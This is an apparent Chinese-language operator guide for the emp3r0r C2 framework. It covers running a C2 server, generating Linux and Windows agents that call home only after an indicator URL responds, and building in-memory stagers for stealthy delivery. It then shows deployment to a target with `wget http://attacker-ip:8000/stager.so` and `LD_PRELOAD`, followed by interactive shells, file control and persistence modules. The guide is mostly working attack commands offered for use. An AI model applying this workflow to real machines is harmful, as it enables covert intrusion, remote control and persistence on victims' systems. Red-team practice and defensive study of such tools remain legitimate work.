# emp3r0r 工作流程

本指南概述了使用 emp3r0r 的典型工作流程，从设置 C2 服务器到管理 agent。

## 1. 启动 C2 服务器

C2 服务器是管理 agent 的中心枢纽。

```bash
# 启动 C2 服务器
emp3r0r server --c2-hosts 'your.domain.com' --port 12345 --operators 2
```

然后，在新的终端窗口（或 tmux 窗格）中，启动客户端控制台：

```bash
emp3r0r client --c2-port 12345 --server-wg-key 'key...' --c2-host your.domain.com
```

这将启动控制台界面。

## 2. 生成 Agent（启用条件 C2）

在控制台生成 agent，并设置指示器 URL + 非零等待窗口，使 agent 仅在指示器在线时呼叫 C2。

```bash
# 在 emp3r0r 控制台
generate --type linux_executable --arch amd64 \
    --indicator https://example.com/ok.txt \
    --indicator-wait-min 60 --indicator-wait-max 180
```

常用标志：

- `--type`: Payload 类型 (`linux_executable`, `linux_so`, `windows_executable`, `windows_dll`)。
- `--arch`: 目标架构 (`amd64`, `386`, `arm64` 等)。
- `--indicator`: agent 连 C2 前轮询的 URL。
- `--indicator-wait-min/--indicator-wait-max`: 轮询回退区间；**wait-max 必须 > 0** 才会启用条件 C2。
- 其他：`--cc`、`--proxy`、`--cdn`、`--kcp` 按需组合。

生成的 agent 保存在 `~/.emp3r0r` 工作目录。

## 3. 设置 Stager（推荐隐蔽投递）

结合 stager + 条件 C2：stager 只在内存解密 agent，agent 在指示器确认前不连 C2。

1. **启动监听器**：用 `emp3r0r-listener` 提供加密的 agent payload；可在前面挂反向代理 (Nginx/CDN)，但 listener 必须作为源站。
2. **配置 Stager**：在控制台 `use stager`，设置 `DOWNLOAD_HOST/PORT/PATH/KEY`、`BUILD_EXE`、`ARCH`，`run` 生成 stager。
3. **配套生成 agent**：在控制台用上面的 `generate --indicator ... --indicator-wait-max > 0` 示例生成带条件 C2 的 agent。
4. **部署到目标**：上传 `stager.so`（优先）或可执行版。
5. **执行**：
   - `.so`：`LD_PRELOAD=./stager.so <cmd>` 或按需用 GDB/语言运行时加载。
   - 可执行：直接运行 `./stager`。

stager 会解密并启动 agent，agent 等待指示器 OK 后再呼叫 C2，提高隐蔽性。

## 4. 部署到目标

将 agent (或 stager) 传输到目标机器。您可以使用 `scp`、`curl`、`wget` 或任何其他方法。

### 执行

如果您使用的是 **stager** (推荐用于隐蔽性)，尤其是共享对象 (`.so`)：

```bash
# 在目标机器上
wget http://attacker-ip:8000/stager.so
# 通过 LD_PRELOAD 执行 (隐蔽)
LD_PRELOAD=./stager.so ls
```

如果您使用的是独立可执行文件：

```bash
chmod +x agent
./agent
```

## 5. 管理 Agent

一旦 agent 运行，它将连接回 C2 服务器。您将在控制台中看到通知。

```bash
# 列出已连接的 agent
ls_targets

# 选择一个 agent 进行交互
target <agent_id>
# 或
target <agent_tag>
```

## 6. 后渗透

选择 agent 后，您可以使用各种模块执行任务。

```bash
# 列出可用模块
ls_modules

# 使用模块
use <module_name>

# 设置模块选项
set <option> <value>

# 运行模块
run
```

### 常见任务

- **文件管理**：直接在控制台中使用 `ls`, `cd`, `cp`, `mv`, `rm`, `get`, `put` 命令。
- **Shell 访问**：使用 `interactive_shell` 模块获取完全交互式 shell。
- **持久化**：使用 `get_persistence` 模块。
